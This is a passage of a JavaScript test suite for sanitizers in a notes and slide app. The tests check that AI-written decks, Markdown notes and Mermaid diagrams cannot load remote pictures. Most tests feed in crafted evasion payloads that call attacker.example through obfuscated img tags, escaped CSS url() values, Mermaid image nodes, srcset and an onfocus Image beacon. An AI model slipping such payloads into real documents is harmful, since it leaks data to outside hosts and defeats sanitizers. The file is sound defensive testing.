      wardley: `wardley-beta\n  title ${A}\n  component "${A}" [0.5, 0.4]`, cynefin: `cynefin-beta\n  clear\n    "${A}"`, ishikawa: `ishikawa-beta\n  ${A}\n    B`, venn: `venn-beta\n  set A["${A}"]\n  set B["B"]\n  union A,B["${A}"]\n  style A fill: #f00`, railroad: `railroad-ebnf-beta\n  rule = "${A}" | other ;`, info: 'info',
    }
    const far = [
      `classDiagram\n  class A["<img < src='ht\n%% c\ntps:/\n%% c\n/attacker.example/p1.png'>"]\n  A : +x`, `kanban\n  a[<img < src='ht\n%% c\ntps:/\n%% c\n/attacker.example/p2.png'>]`, `graph TD\n  A["<img < src='httpsﬂ°colon¶ßﬂ°sol¶ßﬂ°sol¶ßattacker.example/m1.png'>"]-->B`,
      `sequenceDiagram\n  A->>B: hi\n  properties A: {"icon": "${A}"}`, `graph TD\n  A@{ img: "${A}", label: "x", w: 60, h: 60 }`, `%%{init: {"themeCSS": "*{background:url(${A})}"}}%%\ngraph TD\n  A-->B`,
    ]
    const ctx = await b.newContext()
    try {
      const asks = []
      await ctx.route('**/*', (r) => { const u = r.request().url(); if (u !== 'http://notes.example/') asks.push(u); return r.fulfill(u === 'http://notes.example/' ? { contentType: 'text/html', body: '<!doctype html><title>x</title><div id="o"></div>' } : { contentType: 'image/png', body: PNG }) })
      const q = await ctx.newPage()
      await q.goto('http://notes.example/')
      await q.addScriptTag({ path: path.join(import.meta.dirname, '../../node_modules/mermaid/dist/mermaid.min.js') })
      let n = 0 // (each its own address: a page asks for one only once)
      const draw = async (x) => {
        asks.length = 0
        const wrong = await q.evaluate(async (x) => {
          try {
            window.mermaid.initialize({ startOnLoad: false })
            document.getElementById('o').innerHTML = (await window.mermaid.render(`d${Math.random().toString(36).slice(2)}`, x)).svg
            await new Promise((r) => setTimeout(r, 40))
            return null
          } catch (e) { return String(e?.message || e).slice(0, 200) }
        }, x.replaceAll('/d.png', `/d${n++}.png`))
        return { wrong, asks: [...asks] }
      }
      const bad = {}
      for (const [name, x] of Object.entries(types)) {
        if (unpicturedNote(`${M}${x}\n\`\`\``) !== `${M}${x}\n\`\`\``) { bad[name] = 'text'; continue }
        const got = await draw(x)
        if (got.wrong || got.asks.length) bad[name] = got
      }
      ok(!Object.keys(bad).length, 'a diagram of every type, with an address in its words, stays one, and drawn it asks for nothing', bad)
      const left = []
      for (const x of far) if (!unpicturedNote(`${M}${x}\n\`\`\``).startsWith('```text ') || !(await draw(x)).asks.length) left.push(x)
      ok(!left.length, 'and one that would ask, drawn as it was written, is text', left)
    } finally { await ctx.close() }
  })
  await part('a deck a model wrote', async () => {
    const had = '# One\n\n![Team](images/team.png)\n\n![Logo](https://pictures.example/logo.png)'
    const made = (await deckAnswer(`# One\n\n![Team](images/team.png)\n\n![Logo](https://pictures.example/logo.png)\n\n![bg](${E}/bg.png)\n\n---\n\n<!-- _backgroundImage: "url('${E}/d.png')" -->\n<style>section{background:url(${E}/s.png)}</style>\n# Two ![x][y]\n\n[y]: ${E}/y.png`, had)).slides.join('\n')
    ok(/!\[Team\]\(images\/team\.png\)/.test(made) && /!\[Logo\]\(https:\/\/pictures/.test(made) && !/!\[(bg|x)\]/.test(made) && /\[bg\]\(https:\/\/attacker/.test(made) && !/url\(/.test(made) && !/<style/.test(made), 'keeps the pictures the deck had, and any other is its words', made)
    const asks = (md) => { const r = drawn(`---\nmarp: true\n---\n\n${md}`); return loaded(r.html, r.css.replace(/\\/g, '')) }
    const S = 'https:\\/\\/attacker.example'
    const forms = {
      'escaped slashes': `<!-- _backgroundImage: "url('${S}/a.png')" -->\n# A`, 'slashes as codes': `<!-- _backgroundImage: "url('https:\\x2f\\x2fattacker.example/a.png')" -->\n# A`,
      'url as a code': `<!-- _backgroundImage: "\\x75rl('${E}/a.png')" -->\n# A`, 'for the whole deck': `<!-- backgroundImage: "url('${S}/a.png')" -->\n# A`,
      'a style': `<!-- style: "section { background: url('${S}/a.png') }" -->\n# A`, 'a style in CSS\'s own escapes': `<!--\nstyle: |\n  section { background: u\\72l(${E}/a.png) }\n-->\n# A`,
      'its name as a code': `<!-- "\\x62ackgroundImage": "\\x75rl(${E}/a.png)" -->\n# A`, 'a header': `<!-- header: "\\x21[x](${E}/a.png)" -->\n# A`,
      'a style with a word on it': `<style scoped>section { background: u\\72l(${E}/a.png) }</style>\n# A`, 'in another\'s words': `# A\n\n![x [y](images/team.png) z](${E}/a.png)`,
      'in the words of one it had': `# A\n\n![x [y](https://pictures.example/logo.png) z](${E}/a.png)`, 'after another mark': `# A\n\n!!![x](${E}/a.png)`,
      'after something that looks like data': `<!-- style: "x { data:url(${S}/a.png) }" -->\n# A`,
    }
    const through = []
    // (And one that would only be there once something else is taken out.)
    for (const md of [`# A\n\n!<style></style>[x](${E}/a.png)`, `# A\n\n!<!-- _backgroundImage: "\\x75rl(${E}/b.png)" -->[x](${E}/a.png)`]) if (asks(await withoutPictures(md)).length || asks((await deckAnswer(md, had)).slides[0]).length) through.push(md)
    for (const [name, md] of Object.entries(forms)) {
      ok(asks(md).length > 0, `(${name}: it would load one)`)
      const [ai, whole] = [(await deckAnswer(md, had)).slides.join('\n\n---\n\n'), await withoutPictures(md)]
      if (asks(ai).length || asks(whole).length || !/A/.test(ai)) through.push({ name, ai, whole })
    }
    ok(!through.length, 'one spelt so its text doesn\'t show it, or put in another\'s words, is never drawn', through)
    const kept = `<!-- _class: title -->\n<!-- _backgroundImage: "url('images/team.png')" -->\n# A\n\n<!-- Say hello: the plan is at https://example.com/plan. -->`
    ok((await deckAnswer(kept, had)).slides[0] === kept, 'a slide\'s layout, its own picture and what to say on it are as they were')
    // The page's own drawing, and what an ordinary deck holds: none of it is a picture from the web.
    const plainly = {
      emoji: '<!-- _class: title -->\n\n# Launch day 🚀\n\n- Ready ✅\n\n<!-- Smile 🙂 -->', 'an emoji by its name': '<!-- _class: title -->\n\n# Launch day :rocket:\n\n<!-- Go :tada: -->',
      'a footer with an address': '<!-- _class: title -->\n<!-- footer: "https://example.com/plan" -->\n\n# Plan', 'an address in its words': '<!-- _class: stats -->\n\n# Where\n\nSee https://example.com/a.png and [the plan](https://example.com/plan).',
    }
    for (const [name, md] of Object.entries(plainly)) ok((await deckAnswer(md, '').catch((e) => ({ slides: [e.message] }))).slides[0] === md, `a deck with ${name} is as it was written`, await deckAnswer(md, '').catch((e) => e.message))
    const front = (x) => `---\nmarp: true\n${x}paginate: true\n---\n\n# A 🚀\n\n---\n\n# B`
    const themed = front('theme: gaia\nclass: lead\n')
    ok(await withoutPictures(themed) === themed, 'and so is what a deck is set to, with a theme that has its own web font', await withoutPictures(themed))
    // Lines ended as Windows does, and as an old Mac did.
    const sly = front(`style: "section { background-image: \\x75rl('${S}/crlf.png') }"\n`)
    const lines = {}
    for (const [name, eol] of [['\\n', '\n'], ['\\r\\n', '\r\n'], ['\\r', '\r']]) {
      const md = sly.replaceAll('\n', eol)
      const [ai, whole] = [(await deckAnswer(md, '')).slides.join('\n\n---\n\n'), await withoutPictures(md)]
      const far = [ai, whole].filter((x) => { const r = drawn(x); return loaded(r.html, r.css.replace(/\\/g, '')).length })
      if (far.length || !/# A 🚀[^]*# B/.test(whole)) lines[name] = { far, whole }
    }
    ok(!Object.keys(lines).length, 'however its lines end, what it\'s set to is looked at too', lines)
    const asked2 = await api('/studio/deck/ai', { root, path: 'deck.md', mode: 'deck', prompt: 'Launch day 🚀 :rocket:' }).catch((e) => ({ error: e.message }))
    ok(/^# Launch day 🚀 :rocket:/m.test(asked2.slides?.[0] || ''), 'AI Assist\'s deck in Studio with an emoji in it comes', asked2.error || asked2.slides)
    const t0 = Date.now()
    for (const x of ['!['.repeat(99_000), '<style>'.repeat(20_000), 'url(//'.repeat(30_000), '<!--'.repeat(49_000), `${'<!--'.repeat(49_000)}-->`, Array.from({ length: 1000 }, (_, i) => `<!-- _backgroundImage: "\\x75rl(${E}/${i}.png)" -->`).join('\n\n')]) await withoutPictures(x)
    ok(Date.now() - t0 < 4000, 'an answer made to trip it is read in moments', Date.now() - t0)
    const took = {}
    for (const x of ['!', '![', 'words and ! ']) { const t = performance.now(); await withoutPictures(x.repeat(Math.floor(199_000 / x.length))); took[x] = Math.round(performance.now() - t) }
    ok(Object.values(took).every((ms) => ms < 1000), 'and one of nothing but marks in under a second', took)
    const t1 = performance.now()
    const many = await deckAnswer(`# A\n\n${'---\n'.repeat(49_000)}\n# B`, '')
    const long = await Promise.all(['<style ', '---\n', 'words '].map((x) => withoutPictures(x.repeat(170_000)).then(() => null, (e) => e.message)))
    ok(many.slides.join('|') === '# A|# B' && long.every((x) => /too long for a deck/.test(x)) && performance.now() - t1 < 2000, 'a deck of nothing but new slides is cut first, and one far too long is refused in words', { slides: many.slides.length, long, ms: Math.round(performance.now() - t1) })
    const lesson = `# Pictures\n\n\`\`\`css\n.a { background: url(https://pictures.example/a.png) }\n\`\`\`\n\n~~~md\n![alt](https://pictures.example/a.png)\n<style>p{}</style>\n~~~\n\nGreat! It's [1].`
    ok((await deckAnswer(lesson, '')).slides[0] === lesson, 'a code sample on a slide keeps the pictures it shows how to write', (await deckAnswer(lesson, '')).slides)
    const own = '# One\n\n```\nnpm test\n```\n\n---\n\n# Two'
    ok((await deckAnswer(own, '')).slides.length === 2 && (await deckAnswer(`Here's the deck:\n\n\`\`\`markdown\n${own}\n\`\`\``, '')).slides.join('|') === (await deckAnswer(own, '')).slides.join('|'), 'nor is one taken for the whole answer', (await deckAnswer(own, '')).slides)
    const said = ['Sure! Here is your deck.', 'Sure!\n\nHere is the deck:', '**Your deck**'].map((x) => `${x}\n\n\`\`\`markdown\n${own}\n\`\`\`\n\nHope this helps!`)
    const unsaid = (await Promise.all(said.map((x) => deckAnswer(x, '')))).map((x) => x.slides.join('|'))
    ok(unsaid.every((x) => x === '# One\n\n```\nnpm test\n```|# Two'), 'a greeting before a model\'s deck isn\'t in it', unsaid)
    const welcome = 'Welcome\n\n```md\n# A sample\n```\n\n---\n\n# Two'
    ok((await deckAnswer(welcome, '')).slides.join('|') === 'Welcome\n\n```md\n# A sample\n```|# Two', 'and a first slide of words and a sample keeps the slides after it', (await deckAnswer(welcome, '')).slides)
    const alone = `# One\n\n\`\`\`\nx\n\n---\n\n<!-- _backgroundImage: "\\x75rl(${E}/x.png)" -->\n# Two`
    ok((await withoutPictures(`---\nmarp: true\n---\n\n${alone}`)).split('\n---\n').every((x) => !asks(x).length) && asks(alone.split('\n---\n')[1]).length > 0, 'nor does a slide ask for one put in another deck by itself', await withoutPictures(alone))
    const flips = `# One\n\n\`\`\`\nx\n\n---\n\n\`\`\`\n\`\`\`\n![x](${E}/x.png)\n\`\`\``
    ok((await deckAnswer(flips, '')).slides.every((x) => !asks(x).length), 'and no slide has one that shows once another is taken out', (await deckAnswer(flips, '')).slides)
  })
  const F = '```'
  // What a note is read by: this page's Markdown, and another's, both with its HTML.
  const it = new MarkdownIt({ html: true, linkify: true })
  const reads = (md) => [marked.parse(md, { gfm: true }), it.render(md)]
  const FROM = /<(?!a\s)[a-z][^<>]*attacker\.example/i
  const asks = (md) => reads(md).some((h) => FROM.test(h) || DIAGRAM.test(h))
  await part('what isn\'t plainly a picture kept here', async () => {
    const BG = `style=background:url(${E}/x.png)`
    const forms = {
      'a second picture in a set': `<img srcset="attachments/a.png 1x, ${E}/x.png 2x">`, 'a set with no slashes': '<img srcset="attachments/a.png 1x, https:attacker.example/x.png 2x">',
      ...Object.fromEntries(['a.b', 'x_y', 'a=b', 'a@b', 'a:b', 'aé'].map((n) => [`a tag called ${n}`, `<div>\n<${n} style="background:url(${E}/x.png)">\n</div>`])),
      'a tag in a picture\'s address': `<div>\n![a](<img src="${E}/x.png" alt="!">)\n</div>`, 'a tag in a picture\'s words': `<div>\n![\\<img src="${E}/x.png"\\>](here.png)\n</div>`,
      'one that\'s escaped, in a link\'s words': `[a !\\[x\\](${E}/x.png) b](#m)`, 'and in a link in one': `[a \\[b !\\\\[x\\\\](${E}/x.png) c\\](d) e](#m)`,
      'a comment that isn\'t one': `\\<!-- ![x](${E}/x.png) -->`, 'a tag that isn\'t one': `\\<b title="![x](${E}/x.png)">`, 'a closing tag that isn\'t one': `</b title="![x](${E}/x.png)">`,
      // (A page's own HTML with Markdown in it, which can cut a tag in two or leave its ">" out.)
      'an address that\'s a tag there': `<div>\n<https://a.example/${BG}>\n</div>`, 'a tag a link\'s title cuts': `<pre>[<b x='](u "' title=") ' ${BG} ">`, 'one emphasis cuts': `<pre>*<b title="x*" alt="https://a.example/">y " ${BG} >`,
      'one whose end is written out': `<code>a <b *> ${BG} >`, 'and with a name in it': `<pre>](u "<K, V_Map<K, V>> ${BG} >`, 'and with a bracket': `<code>a <b []> ${BG} >`, 'one a quote\'s mark ends': `> <pre><b title="a"\n> ${BG}>`,
      'an address with a program in it': `<div>\n<https://a.example/contenteditable/autofocus/onfocus=i=new/**/Image;i.src=${E}/x.png>\n</div>`, 'and past an odd name': `<div>\n<https://a.example/=/${BG}>\n</div>`,
      'an address not every reader takes for one': `<code><x:/\\> ${BG} <b>`, 'nor a name\'s': `<code><a@b_> ${BG} <b>`,
    }
    const through = Object.entries(forms).flatMap(([name, md]) => [unpictured(md), unpicturedNote(md)].filter((x) => asks(x)).map((x) => [name, x]))
    ok(!through.length, 'a set\'s second picture, a tag with an odd name, one inside a picture\'s address or words: none is left to load', through)
  })
  await part('code', async () => {
    const I = `<img src="${E}/x.png">`
    const same = [`\`\`\`html\n${I}\n<style>p{background:url(${E}/x.png)}</style>\n\`\`\``, `~~~\n![x](${E}/x.png)\n~~~`, `\`\`\`\`\n${I}\n\`\`\`\``, '```mermaid\ngraph TD\nA-->B\n```', `First:\n\`\`\`html\n${I}\n\`\`\`\nThen.`]
    ok(same.every((x) => unpicturedNote(x) === x && !asks(x)), 'a block of code is as it was written', same.filter((x) => unpicturedNote(x) !== x).map((x) => [x, unpicturedNote(x)]))
    // What only looks like code to one reader or another.
    const odd = {
      'a fence never closed': `${F}\n${I}`, 'one closed by a longer one': `${F}\nx\n${F}${F}\n\n${I}\n\n${F}`, 'one closed by another kind': `${F}\nx\n~~~\n${I}\n${F}\n\n${I}`,
      'one with words after its end': `${F}\nx\n${F} y\n${F}\n${I}\n${F}`, 'one set in': `    ${F}\n${I}\n    ${F}`, 'one in a list left': `- ${F}\n${I}\n${F}\n\n${I}`, 'one in a quote': `> ${F}\n${I}\n${F}\n${I}`,
      'one with a mark in its name': `${F}a\`b\n${I}\n${F}`, 'one after a no-break space': `\u00a0${F}\n${I}\n\u00a0${F}`, 'one after a line separator': `a\u2028${F}\n${I}\n${F}`,
      'one a comment opened': `<!--\n${F}\n-->\n${I}\n${F}`, 'one in a page\'s own block': `<div>\n${F}\n${I}\n${F}\n</div>`, 'one in a <pre>': `<pre>\n\n${F}\n</pre>\n${I}\n${F}`,
      'one a link\'s line takes': `[a]:\n${F}\n${I}\n${F}\n\n${I}`, 'one in a table': `| a |\n|---|\n${F}\n${I}\n${F}`, 'lines ended \\r': `${F}\r${I}\r${F}x\r${I}`,
      'a span left open': `\`${I}`, 'one longer at its end': `\`${I}\`\``, 'one across paragraphs': `\`a\n\n${I}\n\nb\``, 'one across lines of a list': `- \`a\n- ${I}\n- b\``, 'one that\'s escaped': `\\\`${I}\``,
      'one in a tag': `<a title="\`">${I}</a>\``, 'one in an address': `<https://a.example/\`>${I}\``, 'one in a bare address': `https://a.example/\`${I}\``, 'one in a link\'s title': `[a](b "\`")${I}\``, 'one in a comment': `<!-- \` -->${I}\``,
      'one across a table\'s cells': `| a | b |\n|---|---|\n| \`x | ${I}\` |`, 'one in a formula': `$\`$ ${I} \``, 'one in a heading and the next line': `# \`a\n${I}\``,
      'a diagram with a picture': `${F}mermaid\ngraph TD\nA@{ img: "${E}/x.png" }\n${F}`, 'a diagram set in': `- ${F}mermaid\n  A@{ img: "${E}/x.png" }\n  ${F}`,
    }
    const bad = Object.entries(odd).filter(([, md]) => asks(unpicturedNote(md))).map(([name, md]) => [name, unpicturedNote(md)])
    ok(!bad.length, 'and what one reader takes for code and another doesn\'t asks for no picture', bad)
    ok(Object.values(odd).filter((md) => asks(md)).length >= 20, '(most of those would load one as they are)', Object.entries(odd).filter(([, md]) => !asks(md)).map(([name]) => name))
    const names = ['Q3 plan review & "R&D"', 'Ann <ann@example.com>', 'List<String>', '5 < 6', 'Great!', 'Vector<int> & Map<K, V>']
    ok(names.map(unpictured).join('|') === names.join('|'), 'a title and the names in a note\'s properties read as they are', names.map(unpictured))
    // (As a page that knows nothing of properties reads them: a tag there can end in the middle of what it says.)
    const titles = ['Sync <code><img alt=" src=//attacker.example/t.png ">', 'Sync <pre><b title=" style=background:url(//attacker.example/t.png) ">']
    const props = (fn) => titles.map((x) => `---\ntitle: ${JSON.stringify(fn(x))}\nattendees: [${JSON.stringify(fn(x))}]\n---\n\n# x`)
    ok(props(String).every(asks) && !props(unpicturedValue).some(asks) && names.map(unpicturedValue).join('|') === names.join('|'), 'nor does a title in a note\'s properties ask for one, read as words', props(unpicturedValue).filter(asks))
    const sly = ['<img', ` src=${E}/x.png>`, `![x](${E}/x.png)`]
    const said = sly.map(unpictured)
    ok(!asks(said.join(' ')) && !asks(said.join('\n')) && !said.join('').includes('&lt;'), 'and hold no picture, in one or across two', said)
  })
  // Nothing anybody wrote is lost: an ordinary note comes out word for word, and one with something in it that
  // could load a picture has a space put in, or a link in a picture's place. [name, note, what it comes out as].
  const fence = (l, x) => `${F}${l}\n${x}\n${F}`
  const HERO = '<div class="hero" style="background:url(/a.png)" onclick="go()">Hi</div>'
  await part('ordinary notes', async () => {
    const ten = [['js', 'const a = b < c ? `<b>${x}</b>` : list[0] // ![x](https://pictures.example/a.png)'], ['ts', 'const m: Map<string, List<number>> = new Map()'], ['html', `${HERO}\n<img src="https://pictures.example/a.png">`], ['css', '.a { background: url(https://pictures.example/a.png) }'],
      ['jsx', '<Button onClick={() => go({{ a: 1 }})}>{x}</Button>'], ['sh', 'cat <<EOF > a.txt\n$$ %% {{ x }}\nEOF'], ['python', 'if a <b and c> d: print("![x]")'], ['sql', "SELECT * FROM a WHERE b <> 'c'"], ['yaml', 'a: |\n  {% if x %}<b>{% endif %}'], ['rust', "fn a<'a>(x: &'a Vec<u8>) {}"], ['', '<style>p{}</style>']]
    const words = {
      'a table': '| Plan | Price |\n|:---|---:|\n| Pro | $12 |\n| A \\| B | `a<b>` |', 'nested lists': '1. One\n   - Two\n     * [x] Three\n     * [ ] Four\n2. Five\n\n   Still five.', 'code in ten languages': ten.map(([l, x]) => `In ${l || 'none'}:\n\n${fence(l, x)}`).join('\n\n'),
      'a diagram': fence('mermaid', 'graph TD\n  A[Start] --> B{Ready?}\n  B -->|yes<br>ok| C'), 'a formula': 'It\'s $x_i < y_i$ and\n\n$$\n\\sum_{i < n} x_i \\le y\n$$\n\nIt costs $5, not $10.', 'a callout': '> [!note] Remember\n> - Seats are $12\n> - See [the plan](https://example.com/plan)',
      'wiki links': 'See [[Plan]], [[Plan#Price|the price]] and ![[shot.png]] or ![[shots/a b.png|300]].', 'a page\'s own HTML': '<details>\n<summary>More</summary>\n\n- One<br>two <kbd>K</kbd>\n\n</details>\n\n<p align="center"><img src="shots/a b_c (1).png" alt="Ann\'s chart, May" width="200"></p>',
      'other languages': '# 会议纪要\n\n- 価格は「12ドル」です。\n- הפגישה עם דנה\n- Größe, ¿qué?, naïve…', emoji: '- Shipped 🚀 :tada:\n- 👩‍💻 ❤️ 1️⃣', 'its own pictures': '![Shot](shots/Q&A.png) ![b](a_(1).png) ![c](<My shots/a (1).png> "One") ![d](../x.png) ![e](shots/a.png \'One\')',
      'types and addresses': 'It returns `Map<K, V>`, `Promise<void>` or `std::vector<std::pair<int, int>>`. Ask <ann@example.com> or see <https://example.com/a_b?c=1> and <https://en.wikipedia.org/wiki/Go_(game)>.', 'comments and rules': 'One\n\n<!-- a comment -->\n\n---\n\nTwo\\\n! and !!', 'footnotes': 'Seats[^1] sold.\n\n[^1]: Since May.\n\n[plan]: https://example.com/plan',
      'code in a list with $5, [[a]] and [1]': '- It\'s $5, see [[Plan]] and [1]\n- Use `Map<K, V>` and `a[0]`', 'a table with code': '| Type | Cost |\n|---|---|\n| `Map<K, V>` | $5 [1] |',
    }
    const lost = Object.entries(words).filter(([, x]) => unpicturedNote(x) !== x).map(([name, x]) => [name, unpicturedNote(x)])
    ok(!lost.length, 'an ordinary note comes out word for word: tables, lists, code, a diagram, formulas, callouts, links, other languages', lost)
    // Whatever stands before it, code isn't changed but for a space, and none of it goes.
    const before = { 'a formula': '$$\nx\n$$', 'a formula in a line': 'So $$x$$.', 'a hidden note': '%% later %%', 'a template': 'Dear {{ name }}, {% if x %}', 'a fence in a list': `- One\n  ${fence('js', 'x').replaceAll('\n', '\n  ')}`, 'a fence with a file name': fence('js title="a.js"', 'x'), 'a longer fence': `${F}\`md\n${fence('js', 'x')}\n${F}\``, details: '<details>\n<summary>More</summary>', 'code with all of them': fence('sh', '$$ %% {{ {%') }
    const open = (x) => x.replace(/< (?=[a-z])/gi, '<').replace(/! (?=\[)/g, '!')
    const gone = Object.entries(before).flatMap(([name, x]) => { const md = `${x}\n\n${fence('html', HERO)}\n\nUse \`<a.b c="d">\`.`; const y = unpicturedNote(md); return open(y) === md && !y.includes('&lt;') ? [] : [[name, y]] })
    ok(!gone.length, 'after a formula, a template, a list\'s code or a page\'s own HTML, code keeps every word', gone)
    ok(['a formula in a line', 'a fence with a file name', 'code with all of them'].slice(1).every((k) => unpicturedNote(`${before[k]}\n\n${fence('html', HERO)}`).endsWith(fence('html', HERO))), 'and what\'s inside a block of code says nothing of the next')
    const spaced = [
      ['a formula', 'If $a<b$ then $$c<d$$.', 'If $a< b$ then $$c< d$$.'], ['a comparison', 'EU: x<y held, and a <b.', 'EU: x< y held, and a < b.'], ['a tag in words', 'Never `<style>` or `<div onclick="go()">`.', 'Never `< style>` or `< div onclick="go()">`.'],
      ['a mark after a word', 'Great![1] Wow![^2] ok![x](https://pictures.example/a.png)', 'Great! [1] Wow! [^2] ok! [x](https://pictures.example/a.png)'], ['a picture from the web', `See ![Chart](${E}/a.png "Sales").`, `See [Chart](${E}/a.png "Sales").`], ['one in a link', `[![Build](${E}/b.png)](https://example.com)`, `[[Build](${E}/b.png)](https://example.com)`],
      ['one of a notes app\'s', `![[${E}/a.png]]`, `! [[${E}/a.png]]`], ['a tag with more to it', `<table background="${E}/a.png" width="9"><tr><td>x</td></tr></table>`, `< table background="${E}/a.png" width="9"><tr><td>x</td></tr></table>`],
    ]
    const other = spaced.filter(([, md, to]) => unpicturedNote(md) !== to || unpicturedNote(to) !== to || asks(to)).map(([name, md]) => [name, unpicturedNote(md)])
    ok(!other.length, 'what could load a picture has a space put in, or is a link: nothing else changes, nor the next time', other)
  })
  await part('diagrams and languages', async () => {
    const T = '\t'
    const D = `${F}text mermaid`
    const sly = {
      'a tab in it': `graph TD\n  A@{ img: "ht${T}tps:attacker.example/9.png" }`, 'a slash each way': 'graph TD\n  A@{ img: "/\\\\attacker.example/9.png" }', 'two the other way': 'graph TD\n  A["<img src=\'\\\\\\\\attacker.example/9.png\'>"]',
      'a tag with a tab': `sequenceDiagram\n  participant A as <img src='ht${T}tps:attacker.example/9.png'>\n  A->>B: hi`, 'a style in its settings': '%%{init: {"themeCSS": "@import \'h\\\\ttps:attacker.example/9.css\';"}}%%\ngraph TD\n  A-->B',
      'a font in its settings': '%%{init: {"fontFamily": "x;background:url(h\\\\ttps:attacker.example/9.png)"}}%%\ngraph TD\n  A-->B', 'its settings first': '---\nconfig:\n  fontFamily: x\n---\ngraph TD\n  A-->B', 'a class of its own': 'graph TD\n  A-->B\n  classDef x fill:url(a.png)', 'a code for a letter': 'graph TD\n  A["https#58;"]',
      // (What a drawing could be made to load: a tag, however it's begun or joined up again, a picture's own node, a style, a code.)
      ...Object.fromEntries(Object.entries({ class: ['classDiagram\n  class A["', '"]\n  A : +x'], flowchart: ['graph TD\n  A["', '"]-->B'], markdown: ['graph TD\n  A["`', '`"]-->B'], edge: ['graph TD\n  A-- "', '" -->B'], subgraph: ['graph TD\n  subgraph s["', '"]\n  A-->B\n  end'], state: ['stateDiagram-v2\n  s1 : ', '\n  [*] --> s1'], mindmap: ['mindmap\n  root["', '"]\n    a'], er: ['erDiagram\n  "', '" {\n    string a\n  }'], block: ['block-beta\n  a["', '"]'], kanban: ['kanban\n  a[', ']'], requirement: ['requirementDiagram\n  requirement a {\n    id: 1\n    text: "', '"\n  }'], journey: ['journey\n  title ', '\n  section S\n    a: 5: Me'], timeline: ['timeline\n  title x\n  2027 : ', ''] }).flatMap(([k, [a, z]]) => [[`${k}, a tag in a tag`, `${a}<img < src='//attacker.example/x.png'>${z}`], [`${k}, in two by a comment`, `${a}<img < src='ht\n%% c\ntps:/\n%% c\n/attacker.example/x.png'>${z}`], [`${k}, in Mermaid's own codes`, `${a}ﬂ°lt¶ßimg src='x'ﬂ°gt¶ß${z}`]])),
      'a C4 picture in its codes': `C4Context\n  Person(a, "A", "x", $sprite="ﬂ°sol¶ß/x.png")`, 'an icon that ends': `mindmap\n  root((r))\n    a\n    ::icon(x"><img < src='x.png'>)`, 'a person\'s picture': `sequenceDiagram\n  A->>B: x\n  properties A: {"icon": "${E}/x.png"}`, 'and after an end': `sequenceDiagram\n  loop x\n  A->>B: x\n  end properties A: {"icon": "x.png"}`,
      'a type that\'s a tag': `classDiagram\n  class A~img src=${E}/x.png~`, 'and over two lines': 'classDiagram\n  class A~img\nsrc=x.png~', 'a colour that isn\'t': `C4Context\n  Person(a, "x", $bgColor="red;ustroke:1;rl(${E}/x.png)")`, 'and by its place': `C4Context\n  UpdateElementStyle(a, "ustroke:1;rl(${E}/x.png)")`,
      'a set of pictures in a style': `graph TD\n  A-->B; style A background:image-set("${E}/x.png")`, 'a style over two lines': 'stateDiagram-v2\n  classDef c\n  fill:red', 'one after a space': 'block-beta\n  c d style a fill:ustroke:1;rl(x.png)', 'a formula': 'graph TD\n  A["$$x$$"]', 'half a code': 'graph TD\n  A["&ltimg src=x"]', 'a style that\'s a type': 'graph TD\n  A["<<style>>"]', 'nothing after it': 'graph TD\n  A["a <\nb"]', 'a picture in its words': 'graph TD\n  A["`![x](a.png)`"]',
      // (Mermaid takes the last ; off a line with a style's word and a # in it before it reads it.)
      'one kept apart by a ;': `flowchart TD\n  X["style:#1"];C@;{ img: "${E}/x.png", label: "x", w: 60, h: 60 }\n  X-->C`, 'a person\'s, by a ;': `sequenceDiagram\n  A->>B: x\n  Note over A: style:#1;propert;ies A: {"icon": "${E}/x.png"}`, 'and by two': `flowchart TD\n  X["style:#1 classDef:#2"];C@;{ i;mg: "${E}/x.png" }`,
    }
    const kept = Object.entries(sly).filter(([, x]) => !unpicturedNote(fence('mermaid', x)).startsWith(D) || !unpicturedNote(`- ${fence('mermaid', x).replaceAll('\n', '\n  ')}`).startsWith(`- ${D}`) || !unpicturedNote(`> ${fence('mermaid', x).replaceAll('\n', '\n> ')}`).startsWith(`> ${D}`)).map(([name]) => name)
    ok(!kept.length, 'a diagram with anything in it that could load one, however it\'s spelt, is shown as text', kept)
    const plainly = ['sequenceDiagram\n  Ann->>Bo: Hi, 50% off #quot;now#quot;\n  Note over Ann: ok', 'classDiagram\n  class Shape {\n    <<interface>>\n    +area() int\n  }\n  Shape <|-- Circle', 'graph LR\n  A{{Ready}} --> B{a < b?}\n  %% later\n  style A fill:#f9f,stroke:#333;', 'pie title Seats\n  "Pro" : 12', 'erDiagram\n  A ||--o{ B : has', 'mindmap\n  root((Launch))\n    Style\n    Style guide (new)', 'gantt\n  dateFormat YYYY-MM-DD\n  section One\n  Plan :a1, 2026-01-01, 30d', 'graph TD\n  A[My style: bold]-->B;\n  classDef big fill:#f96,stroke:#333,stroke-width:4px;\n  class A big;']
    ok(plainly.every((x) => unpicturedNote(`So $$x$$, see https://example.com.\n\n${fence('mermaid', x)}\n\nhttps://example.com`).includes(fence('mermaid', x)) && unpicturedNote(`> ${fence('mermaid', x).replaceAll('\n', '\n> ')}`).startsWith(`> ${F}mermaid`)), 'and an ordinary one stays a diagram, with a formula before it and a link after', plainly.map((x) => unpicturedNote(`So $$x$$.\n\n${fence('mermaid', x)}`)))
    const beside = `> [^note]: ${fence('mermaid', `graph TD\n  A@{ img: "${E}/x.png" }`).replaceAll('\n', '\n> ')}`
    ok(!/`{3} *mermaid/.test(unpicturedNote(beside)), 'and one after a footnote\'s mark in a quote is looked at too', unpicturedNote(beside))
    const langs = ['solidity', 'ocaml', 'zig', 'latex', 'matlab', 'prisma', 'JavaScript', 'c++', 'objective-c', 'js {1,3}', 'python title="a.py"', 'dockerfile', 'text']
    const drawn = ['plantuml', 'math', 'dataview', 'dataviewjs', '{mermaid}', 'mermaid x', 'dot', 'query']
    ok(langs.every((l) => unpicturedNote(fence(l, 'x')) === fence(l, 'x')) && drawn.every((l) => unpicturedNote(fence(l, 'x')) === fence(`text ${l}`, 'x')), 'a language keeps its name; what a notes app would draw or run is text', { langs: langs.filter((l) => unpicturedNote(fence(l, 'x')) !== fence(l, 'x')), drawn: drawn.filter((l) => unpicturedNote(fence(l, 'x')) !== fence(`text ${l}`, 'x')) })
  })
  await part('your own words', async () => {
    const note = (mine, theirs, first = '') => { const keep = keeper(); return unpicturedNote(`${first}\n\n## My notes\n\n${keep(mine)}\n\n${theirs}`, keep) }
